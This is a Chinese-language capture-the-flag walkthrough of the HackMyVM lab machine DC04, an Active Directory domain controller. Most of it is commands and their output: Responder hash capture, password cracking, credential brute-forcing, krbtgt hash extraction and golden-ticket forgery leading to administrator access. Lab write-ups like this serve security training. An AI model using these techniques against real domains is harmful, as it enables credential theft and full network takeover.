---
date: 2025-04-02T17:32:58+08:00
title : 'HackMyVM-DC04'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.31.237 -p $ports -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-02 05:30 EDT
Nmap scan report for DC01 (192.168.31.237)
Host is up (0.0010s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Apache httpd 2.4.58 ((Win64) OpenSSL/3.1.3 PHP/8.2.12)
|_http-title: Did not follow redirect to http://soupedecode.local
|_http-server-header: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-04-03 01:30:43Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: SOUPEDECODE.LOCAL0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: SOUPEDECODE.LOCAL0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49680/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49710/tcp open  msrpc         Microsoft Windows RPC
MAC Address: 08:00:27:B0:F5:6A (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022|11|2016 (97%)
OS CPE: cpe:/o:microsoft:windows_server_2022 cpe:/o:microsoft:windows_11 cpe:/o:microsoft:windows_server_2016
Aggressive OS guesses: Microsoft Windows Server 2022 (97%), Microsoft Windows 11 21H2 (91%), Microsoft Windows Server 2016 (91%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: 15h59m59s
| smb2-time:
|   date: 2025-04-03T01:31:35
|_  start_date: N/A
|_nbstat: NetBIOS name: DC01, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:b0:f5:6a (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 98.16 seconds

$ gobuster dir -u http://soupedecode.local -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt --random-agent -b 401,403,404,500 -x php,html -t 10
/index.php            (Status: 302) [Size: 0] [--> http://soupedecode.local]
/examples             (Status: 503) [Size: 403]
/licenses             (Status: 301) [Size: 343] [--> http://192.168.56.126/licenses/]
/server-status        (Status: 200) [Size: 9883]
/server-info          (Status: 200) [Size: 102064]


$ curl http://soupedecode.local/server-info 2>/dev/null | grep soupedecode.local
<dt><strong>Hostname/port:</strong> <tt>soupedecode.local:8080</tt></dt>
<dd><tt>&nbsp;&nbsp;56:&nbsp;&nbsp;&nbsp;ServerName <i>heartbeat.soupedecode.local</i></tt></dd>
<address>Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12 Server at soupedecode.local Port 8080</address>
```

是一个登录页面

这里使用 burp 爆破

用户名 admin 字典 /usr/share/seclists/Passwords/Default-Credentials/default-passwords.txt

```text
admin:nimda
```

是一个输入 ip 地址的东西

我们本地使用 nc 看看

没有连接信息，很奇怪，我们尝试使用 wireshark 进行分析

有一些 NBNS 协议的请求

NBNS是NetBIOS name service的缩写，是NetBIOS的命名服务，用于将NetBIOS名称映射到IP地址上，是NetBIOS-over-TCP(NBT)协议族的一份子。NBNS是动态DNS的一种，Microsoft的NBNS实现称为WINS。路由器可以通过发送NBNS状态请求以获取设备名，windows PC 接收到后通过WINS或将本地缓存发送命名信息给路由器。

```text
$ sudo responder -I eth0 -Pdv
...
[*] [DHCP] Found DHCP server IP: 192.168.31.1, now waiting for incoming requests...
[SMB] NTLMv2-SSP Client   : 192.168.31.237
[SMB] NTLMv2-SSP Username : soupedecode\websvc
[SMB] NTLMv2-SSP Hash     : websvc::soupedecode:bf7241e2e3cc4acb:38BE8D3FE58D4991461937F28E4DEF87:0101000000000000004324DE93A3DB0128696909FC7D62CE00000000020008004C0033004900420001001E00570049004E002D00430041004B005700360042004D004F0051004100530004003400570049004E002D00430041004B005700360042004D004F005100410053002E004C003300490042002E004C004F00430041004C00030014004C003300490042002E004C004F00430041004C00050014004C003300490042002E004C004F00430041004C0007000800004324DE93A3DB0106000400020000000800300030000000000000000000000000400000647BC4A1CA52B312456E59DEDDD66A8F77EB6C166C14352CCA331F3FA22E45FB0A001000000000000000000000000000000000000900260063006900660073002F003100390032002E003100360038002E00330031002E003100380037000000000000000000
```

可以看到成功获得一组 hash

```text
$ john --wordlist=/usr/share/wordlists/rockyou.txt hash
jordan23         (websvc)

$ crackmapexec smb soupedecode.local -u websvc -p jordan23 --shares
SMB         soupedecode.local 445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         soupedecode.local 445    DC01             [-] SOUPEDECODE.LOCAL\websvc:jordan23 STATUS_PASSWORD_EXPIRED
```

密码策略有问题，我们上机登录改一下密码

```text
websvc:p@ssw0rd

$ crackmapexec smb soupedecode.local -u websvc -p p@ssw0rd --shares
$ crackmapexec smb soupedecode.local -u websvc -p p@ssw0rd --shares
SMB         soupedecode.local 445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         soupedecode.local 445    DC01             [+] SOUPEDECODE.LOCAL\websvc:p@ssw0rd
SMB         soupedecode.local 445    DC01             [+] Enumerated shares
SMB         soupedecode.local 445    DC01             Share           Permissions     Remark
SMB         soupedecode.local 445    DC01             -----           -----------     ------
SMB         soupedecode.local 445    DC01             ADMIN$                          Remote Admin
SMB         soupedecode.local 445    DC01             C               READ
SMB         soupedecode.local 445    DC01             C$                              Default share
SMB         soupedecode.local 445    DC01             IPC$            READ            Remote IPC
SMB         soupedecode.local 445    DC01             NETLOGON        READ            Logon server share
SMB         soupedecode.local 445    DC01             SYSVOL          READ            Logon server share
```

没有远程权限

```text
$ crackmapexec winrm soupedecode.local -u websvc -p p@ssw0rd
SMB         soupedecode.local 5985   DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:SOUPEDECODE.LOCAL)
HTTP        soupedecode.local 5985   DC01             [*] http://soupedecode.local:5985/wsman
WINRM       soupedecode.local 5985   DC01             [-] SOUPEDECODE.LOCAL\websvc:p@ssw0rd

$ sudo ntpdate soupedecode.local
2025-04-02 22:10:47.176077 (-0400) +57599.613483 +/- 0.001878 soupedecode.local 192.168.31.237 s1 no-leap
CLOCK: time stepped by 57599.613483

$ smbclient //soupedecode.local/C -U 'soupedecode.local\websvc'
Password for [SOUPEDECODE.LOCAL\websvc]: p@ssw0rd
Try "help" to get a list of possible commands.
smb: \> dir
  $WinREAgent                        DH        0  Sat Jun 15 15:19:51 2024
  Documents and Settings          DHSrn        0  Sat Jun 15 22:51:08 2024
  DumpStack.log.tmp                 AHS    12288  Wed Apr  2 21:25:10 2025
  pagefile.sys                      AHS 1476395008  Wed Apr  2 21:25:10 2025
  PerfLogs                            D        0  Sat May  8 04:15:05 2021
  Program Files                      DR        0  Sat Jun 15 13:54:31 2024
  Program Files (x86)                 D        0  Sat May  8 05:34:13 2021
  ProgramData                       DHn        0  Tue Nov  5 16:44:31 2024
  Recovery                         DHSn        0  Sat Jun 15 22:51:08 2024
  System Volume Information         DHS        0  Sat Jun 15 15:02:21 2024
  Users                              DR        0  Wed Nov  6 20:55:53 2024
  Windows                             D        0  Thu Nov  7 17:32:13 2024
  xampp                               D        0  Tue Nov  5 17:56:28 2024

                12942591 blocks of size 4096. 10593313 blocks available

smb: \Users\> dir
  .                                  DR        0  Wed Nov  6 20:55:53 2024
  ..                                DHS        0  Tue Nov  5 18:30:29 2024
  Administrator                       D        0  Sat Jun 15 15:56:40 2024
  All Users                       DHSrn        0  Sat May  8 04:26:16 2021
  Default                           DHR        0  Sat Jun 15 22:51:08 2024
  Default User                    DHSrn        0  Sat May  8 04:26:16 2021
  desktop.ini                       AHS      174  Sat May  8 04:14:03 2021
  fjudy998                            D        0  Wed Nov  6 20:55:33 2024
  ojake987                            D        0  Wed Nov  6 20:55:16 2024
  Public                             DR        0  Sat Jun 15 13:54:32 2024
  rtina979                            D        0  Wed Nov  6 20:54:39 2024
  websvc                              D        0  Wed Nov  6 20:44:11 2024
  xursula991                          D        0  Wed Nov  6 20:55:28 2024

                12942591 blocks of size 4096. 10593313 blocks available
$ impacket-lookupsid 'SOUPEDECODE.LOCAL/websvc@192.168.31.237'
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

Password:
[*] Brute forcing SIDs at 192.168.31.237
[*] StringBinding ncacn_np:192.168.31.237[\pipe\lsarpc]
[*] Domain SID is: S-1-5-21-2986980474-46765180-2505414164
...
2164: SOUPEDECODE\websvc (SidTypeUser)
```

或者

```text
$ netexec smb SOUPEDECODE.LOCAL -u websvc -p 'p@ssword' --rid-brute | grep SidTypeUser |cut -d: -f2 |cut -d \\ -f2 |cut -d ' ' -f1 > names.txt
```

先拿一个 user.txt

```text
smb: \Users\websvc\Desktop\> get user.txt
getting file \Users\websvc\Desktop\user.txt of size 32 as user.txt (1.2 KiloBytes/sec) (average 1.2 KiloBytes/sec)

$ cat user.txt
709e449a996a85aa7deaf18c79515d6a

$ rpcclient -U "websvc%p@ssw0rd" soupedecode.local -c "querydispinfo" | grep rtina
index: 0x131f RID: 0x7fd acb: 0x00020010 Account: rtina979      Name: Reed Tina Desc: Default Password Z~l3JhcV#7Q-1#M
```

这个也需要我们登录一下修改一下密码

```text
$ crackmapexec smb soupedecode.local -u 'rtina979' -p 'p@ssw0rd' --shares
SMB         soupedecode.local 445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         soupedecode.local 445    DC01             [+] SOUPEDECODE.LOCAL\rtina979:p@ssw0rd
SMB         soupedecode.local 445    DC01             [+] Enumerated shares
SMB         soupedecode.local 445    DC01             Share           Permissions     Remark
SMB         soupedecode.local 445    DC01             -----           -----------     ------
SMB         soupedecode.local 445    DC01             ADMIN$                          Remote Admin
SMB         soupedecode.local 445    DC01             C               READ
SMB         soupedecode.local 445    DC01             C$                              Default share
SMB         soupedecode.local 445    DC01             IPC$            READ            Remote IPC
SMB         soupedecode.local 445    DC01             NETLOGON        READ            Logon server share
SMB         soupedecode.local 445    DC01             SYSVOL          READ            Logon server share

$ smbclient //soupedecode.local/C -U 'soupedecode.local\rtina979'
smb: \Users\rtina979\Documents\> dir
  .                                  DR        0  Thu Nov  7 17:35:52 2024
  ..                                  D        0  Wed Nov  6 20:54:39 2024
  My Music                        DHSrn        0  Wed Nov  6 20:54:39 2024
  My Pictures                     DHSrn        0  Wed Nov  6 20:54:39 2024
  My Videos                       DHSrn        0  Wed Nov  6 20:54:39 2024
  Report.rar                          A   712046  Thu Nov  7 08:35:49 2024

                12942591 blocks of size 4096. 10595195 blocks available
```

下载下来看看

```text
smb: \Users\rtina979\Documents\> get Report.rar
$ rar2john Report.rar > hash
$ john --wordlist=/usr/share/wordlists/rockyou.txt hash
PASSWORD123      (Report.rar)

$ unrar e Report.rar

UNRAR 7.10 beta 3 freeware      Copyright (c) 1993-2025 Alexander Roshal

Enter password (will not be echoed) for Report.rar:


Extracting from Report.rar

Extracting  Pentest Report.htm                                        OK
Extracting  m2-unbound-source-serif-pro.css                           OK
Extracting  main-branding-base.W9J-2zkF03j8TkriAGn1Tg.12.css          OK
Extracting  dart.min.js                                               OK
Extracting  google-analytics_analytics.js                             OK
Extracting  highlight.min.js                                          OK
Extracting  main-base.bundle.IcW7tD43-xaHoBj2_P6wLQ.12.js             OK
Extracting  main-common-async.bundle.SkTeOM8g4JVEInYAgrgW9Q.12.js     OK
Extracting  main-notes.bundle.qVLVB-ghGjYQMo6npDHNjw.12.js            OK
Extracting  main-posters.bundle.JMIo8YhZ0NhbVObiML4nWQ.12.js          OK


SMB         192.168.56.126  445    DC01             krbtgt:502:aad3b435b51404eeaad3b435b51404ee:0f55cdc40bd8f5814587f7e6b2f85e6f:::
SMB         192.168.56.126  445    DC01             soupedecode.local\bmark0:1103:aad3b435b51404eeaad3b435b51404ee:d72c66e955a6dc0fe5e76d205a630b15:::
SMB         192.168.56.126  445    DC01             soupedecode.local\otara1:1104:aad3b435b51404eeaad3b435b51404ee:ee98f16e3d56881411fbd2a67a5494c6:::
SMB         192.168.56.126  445    DC01             soupedecode.local\kleo2:1105:aad3b435b51404eeaad3b435b51404ee:bda63615bc51724865a0cd0b4fd9ec14:::
```

在AD渗透中，一旦拥有了krbtgt的hash，就可以取得Golden Ticket。首先，获取DOMAIN的SID。

即使krbtgt账户被禁用，只要其NTLM哈希有效，仍可生成黄金票据。Kerberos票据的验证依赖哈希而非账户状态。

```text
$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
192.168.31.237  soupedecode.local heartbeat.soupedecode.local dc01.soupedecode.local

$ sudo cat /etc/krb5.conf
[libdefault]
        default_realm = SOUPEDECODE.LOCAL
[realms]
        SOUPEDECODE.LOCAL = {
                kdc = dc01.soupedecode.local
                admin_server = dc01.soupedecode.local
        }
[domain_realm]
        soupedecode.local = SOUPEDECODE.LOCAL
        .soupedecode.local = SOUPEDECODE.LOCAL

$ systemctl stop systemd-timesyncd
$ export KRB5CCNAME=administrator.ccache;sudo ntpdate soupedecode.local;impacket-ticketer -nthash 0f55cdc40bd8f5814587f7e6b2f85e6f -domain-sid S-1-5-21-2986980474-46765180-2505414164 -domain soupedecode.local administrator;sudo ntpdate soupedecode.local;evil-winrm -i dc01.soupedecode.local -u administrator -r soupedecode.local

C:\Users\administrator\Desktop>type root.txt
1c66eabe105636d7e0b82ec1fa87cb7a
```
